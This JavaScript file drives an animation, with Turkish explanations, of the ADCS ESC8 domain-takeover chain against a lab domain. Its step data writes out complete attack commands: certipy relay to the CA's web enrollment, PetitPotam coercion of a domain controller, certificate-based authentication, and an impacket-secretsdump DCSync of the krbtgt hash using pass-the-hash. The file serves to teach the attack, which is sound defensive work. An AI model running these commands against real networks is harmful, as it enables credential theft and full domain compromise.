/* ADCS ESC8 akış animasyonu (motor: anim-core.js) */
KAnim((h) => {
  "use strict";
  const { $, el, op, pos, fade, alongPath, flyTo, pop, ring, pill, ticket, keyShape, renderZoom, reveal, wait, later, drawArc } = h;

  const Z = [
    {
      title: "CORP-CA",
      hl: [[2]],
      rows: [
        [["CA          ", "t-m"], "CORP-CA (ca01.corp.local)"],
        [["web         ", "t-m"], "http://ca01.corp.local/certsrv/"],
        [["kimlik      ", "t-m"], ["NTLM · EPA kapalı", "t-a"]],
        [["template    ", "t-m"], "DomainController"],
        [],
        [["elde: jdoe (parola: Winter2025!)", "t-m"]],
      ],
    },
    {
      title: "Relay · 10.0.0.99",
      hl: [[1]],
      rows: [
        [["dinle     ", "t-m"], "SMB 445"],
        [["hedef     ", "t-m"], ["http://ca01.corp.local/certsrv/", "t-a"]],
        [["template  ", "t-m"], "DomainController"],
        [],
        [["Gelen NTLM kimliği CA'ya aktarılacak.", "t-m"]],
      ],
    },
    {
      title: "Coercion · DC01",
      hl: [[5]],
      rows: [
        [["MS-EFSR    ", "t-bold"], "EfsRpcOpenFileRaw"],
        ["           yol = \\\\10.0.0.99\\share\\x"],
        [],
        [["DC01   ", "t-m"], "10.0.0.99'a NTLM ile bağlanır"],
        [["relay  ", "t-m"], "kimliği CA01'e aktarır"],
        [["HTTP       ", "t-bold"], "DC01$ olarak giriş ", ["✓", "t-ok"]],
      ],
    },
    {
      title: "Sertifika · CA01",
      hl: [[4]],
      rows: [
        [["istek    ", "t-bold"], "CSR · template DomainController"],
        [["kimlik   ", "t-m"], "DC01$ (relay)"],
        [],
        [["CA  ", "t-m"], "DC01$ enroll edebilir mi? ", ["✓", "t-ok"]],
        [["sertifika ", "t-bold"], ["DNS dc01.corp.local", "t-a"]],
        [["          CORP-CA imzalı · dc01.pfx", "t-m"]],
      ],
    },
    {
      title: "PKINIT · DC01:88",
      hl: [[3]],
      rows: [
        [["AS-REQ     ", "t-bold"], "cname = DC01$"],
        ["           sertifikanın key'iyle imzalı"],
        [],
        [["KDC  ", "t-m"], "CORP-CA'ya güveniyor mu? ", ["✓", "t-ok"]],
        [["AS-REP     ", "t-bold"], ["TGT", "t-b"], " · DC01$"],
        [["NT hash    ", "t-bold"], "3c9e1b7f0a2d48e6c5f19b3a7d2e40c8"],
      ],
    },
    {
      title: "DCSync · DC01",
      hl: [[1, "ok"]],
      rows: [
        [["DRSUAPI    ", "t-bold"], "DC01$ olarak replikasyon"],
        [["krbtgt     ", "t-m"], ["NT 7c1e9f04b2a85d3e6f19c0a7…", "t-ok t-bold"]],
        [],
        [["Başlangıçta yalnızca jdoe'nin parolası vardı.", "t-m"]],
      ],
    },
  ];

  const ATT = { x: 150, y: 196 };
  const DC = { x: 600, y: 196 };
  const CA = { x: 850, y: 196 };
  const SLOT = [{ x: 112, y: 407 }, { x: 240, y: 409 }, { x: 368, y: 409 }];
  const L = { req: $("lane-req"), res: $("lane-res"), req2: $("lane2-req"), res2: $("lane2-res") };
  const P0 = (path) => path.getPointAtLength(0);
  const P1 = (path) => path.getPointAtLength(path.getTotalLength());

  const S = {
    att: $("n-att"), dc: $("n-dc"), ca: $("n-ca"), lanes: $("lanes"), lanes2: $("lanes2"),
    laneLabel: $("lane-label"), lane2Label: $("lane2-label"),
    loot: [$("loot-cert"), $("loot-tgt"), $("loot-hash")],
    arcG: $("arc-g"), arc: $("arc"), arcLabel: $("arc-label"), dcOk: $("dc-ok"), caOk: $("ca-ok"),
  };
  const LOGIN = "DC01$ olarak DCSync";

  function reset() {
    [S.att, S.dc, S.ca, S.lanes, S.lanes2, ...S.loot, S.arcG, S.dcOk, S.caOk].forEach((n) => op(n, 0));
    S.dcOk.style.transform = ""; S.caOk.style.transform = "";
    S.arcLabel.textContent = "";
    S.laneLabel.textContent = ""; S.lane2Label.textContent = "";
    op(S.arcLabel, 1);
  }

  function doc(sealed) {
    const g = el("g", { class: "tkt" });
    el("use", { href: sealed ? "#i-cert" : "#i-doc", x: -20, y: -24, width: 40, height: 48 }, g);
    return g;
  }

  const steps = [
    {
      short: "Başlangıç",
      title: "Başlangıç: HTTP üzerinden Web Enrollment",
      body: "CORP-CA'da {{webenroll|Web Enrollment}} kurulu ve HTTP üzerinden NTLM kabul ediyor. {{epa|EPA}} kapalı olduğu için başka bir makineden relay edilen NTLM kimliği bu sayfada geçerli olur. certipy find bunu ESC8 olarak işaretler.",
      tech: "certipy find -u jdoe@corp.local -p 'Winter2025!' -dc-ip 10.0.0.10 -vulnerable -stdout",
      final() {
        op(S.att, 1); op(S.dc, 1); op(S.ca, 1); op(S.lanes, 1); op(S.lanes2, 1);
        renderZoom(Z[0]);
      },
      async play() {
        const r = renderZoom(Z[0], true);
        await Promise.all([
          fade(S.att, 1, 500),
          later(150, () => fade(S.dc, 1, 500)),
          later(300, () => fade(S.ca, 1, 500)),
          later(450, () => fade(S.lanes, 1, 600)),
          later(600, () => fade(S.lanes2, 1, 600)),
        ]);
        fade(r.hl[2], 1, 300);
        await reveal(r, 140);
      },
    },
    {
      short: "Relay",
      title: "Saldırgan relay dinleyicisini başlatır",
      body: "Saldırgan kendi makinesinde SMB'yi dinleyen bir {{relay|relay}} başlatır. Gelen NTLM kimliğini CA'nın /certsrv sayfasına aktaracak ve o hesap adına DomainController template'iyle sertifika isteyecek.",
      tech: "certipy relay -target http://ca01.corp.local -template DomainController",
      final() {
        S.lane2Label.textContent = "HTTP · /certsrv";
        renderZoom(Z[1]);
      },
      async play() {
        S.lane2Label.textContent = "HTTP · /certsrv";
        const r = renderZoom(Z[1], true);
        ring(ATT);
        await wait(300);
        ring(ATT);
        fade(r.hl[1], 1, 300);
        await reveal(r, 180);
      },
    },
    {
      short: "Coercion",
      title: "DC01 coerce edilir, kimliği CA'ya relay edilir",
      body: "jdoe'nin credential'ıyla DC01, MS-EFSR üzerinden saldırgana {{coerce|coerce}} edilir (PetitPotam). DC01 saldırgana NTLM ile bağlanır; relay bu kimlik doğrulamasını olduğu gibi CA01'e iletir. CA, karşısında DC01$ olduğunu sanır.",
      tech: "python3 PetitPotam.py -u jdoe -p 'Winter2025!' -d corp.local 10.0.0.99 10.0.0.10",
      final() {
        S.laneLabel.textContent = "MS-EFSR · SMB";
        S.lane2Label.textContent = "HTTP · /certsrv";
        renderZoom(Z[2]);
      },
      async play() {
        S.laneLabel.textContent = "MS-EFSR · SMB";
        S.lane2Label.textContent = "HTTP · /certsrv";
        const r = renderZoom(Z[2], true);
        reveal(r.slice(0, 2), 180);
        const p = pill("PetitPotam");
        await alongPath(p, L.req, 1000);
        p.remove();
        ring(DC);
        await wait(250);
        const n = pill("NTLM · DC01$");
        n.classList.add("err");
        pos(n, P0(L.res).x, P0(L.res).y);
        fade(r[3], 1, 300);
        await alongPath(n, L.res, 1000);
        ring(ATT);
        fade(r[4], 1, 300);
        await flyTo(n, P1(L.res), P0(L.req2), 300, { lift: 10 });
        await alongPath(n, L.req2, 1200);
        n.remove();
        ring(CA);
        fade(r.hl[5], 1, 300);
        await fade(r[5], 1, 300);
      },
    },
    {
      short: "Sertifika",
      title: "CA, DC01$ adına sertifika verir",
      body: "Relay, DC01$ olarak açtığı oturumda bir sertifika isteği gönderir. DC'ler DomainController template'ine enroll edebildiği için CA isteği onaylar ve DC01$ adına bir sertifika verir.",
      final() {
        S.lane2Label.textContent = "HTTP · /certsrv";
        op(S.loot[0], 1);
        renderZoom(Z[3]);
      },
      async play() {
        S.lane2Label.textContent = "HTTP · /certsrv";
        const r = renderZoom(Z[3], true);
        reveal(r.slice(0, 2), 160);
        const d = doc(false);
        pos(d, P0(L.req2).x, P0(L.req2).y, 0.8);
        await alongPath(d, L.req2, 1100, 0.8);
        d.remove();
        ring(CA);
        await reveal(r.slice(2, 4), 220);
        ring(CA, "ok");
        await pop(S.caOk);
        fade(r.hl[4], 1, 300);
        reveal(r.slice(4), 200);
        const c = doc(true);
        pos(c, P0(L.res2).x, P0(L.res2).y, 0.8);
        await alongPath(c, L.res2, 1200, 0.8);
        await flyTo(c, P1(L.res2), SLOT[0], 700, { s0: 0.8, s1: 1.2, lift: 30 });
        c.remove();
        op(S.loot[0], 1);
        fade(S.caOk, 0, 400);
      },
    },
    {
      short: "PKINIT",
      title: "Sertifikayla DC01$ için TGT ve NT hash alınır",
      body: "Sertifika {{pkinit|PKINIT}} ile DC'ye sunulur ve DC01$ için TGT alınır. certipy aynı anda {{unpac|UnPAC-the-hash}} ile DC01$'ın NT hash'ini de çıkarır.",
      tech: "certipy auth -pfx dc01.pfx -dc-ip 10.0.0.10",
      final() {
        S.laneLabel.textContent = "Kerberos · 88";
        op(S.loot[1], 1); op(S.loot[2], 1);
        renderZoom(Z[4]);
      },
      async play() {
        S.laneLabel.textContent = "Kerberos · 88";
        const r = renderZoom(Z[4], true);
        reveal(r.slice(0, 2), 180);
        const c = doc(true);
        await flyTo(c, SLOT[0], P0(L.req), 700, { s0: 1.2, s1: 0.8, lift: 30 });
        await alongPath(c, L.req, 1000, 0.8);
        c.remove();
        ring(DC);
        await wait(300);
        fade(r.hl[3], 1, 300);
        reveal(r.slice(2, 5), 220);
        const t = ticket("c-krb");
        pos(t, P0(L.res).x, P0(L.res).y, 0.75);
        op(t, 0);
        await fade(t, 1, 200);
        await alongPath(t, L.res, 1100, 0.75);
        await flyTo(t, P1(L.res), SLOT[1], 700, { s0: 0.75, s1: 1, lift: 30 });
        t.remove();
        op(S.loot[1], 1);
        fade(r[5], 1, 300);
        await fade(S.loot[2], 1, 400);
      },
    },
    {
      short: "DCSync",
      title: "DC01$ hash'iyle DCSync",
      body: "DC machine account'ları replikasyon yetkisine sahiptir. DC01$'ın NT hash'iyle {{dcsync|DCSync}} yapılır ve krbtgt hash'i alınır. Bununla <a href=\"../golden-ticket/index.html\">Golden Ticket</a> üretilebilir.",
      tech: "impacket-secretsdump -just-dc-user krbtgt -hashes :3c9e1b7f0a2d48e6c5f19b3a7d2e40c8 'corp.local/DC01$'@dc01.corp.local",
      final() {
        op(S.lanes, 0); op(S.lanes2, 0);
        op(S.arcG, 1); op(S.dcOk, 1);
        S.arcLabel.textContent = LOGIN;
        renderZoom(Z[5]);
      },
      async play() {
        const r = renderZoom(Z[5], true);
        fade(S.lanes, 0, 400);
        fade(S.lanes2, 0, 400);
        op(S.arcG, 1);
        S.arcLabel.textContent = LOGIN;
        op(S.arcLabel, 0);
        fade(S.arcLabel, 1, 500);
        const k = keyShape("c-acc");
        await drawArc(S.arc, k);
        k.remove();
        ring(DC, "ok");
        await pop(S.dcOk);
        fade(r.hl[1], 1, 300);
        await reveal(r, 140);
      },
    },
  ];

  return { reset, steps };
});
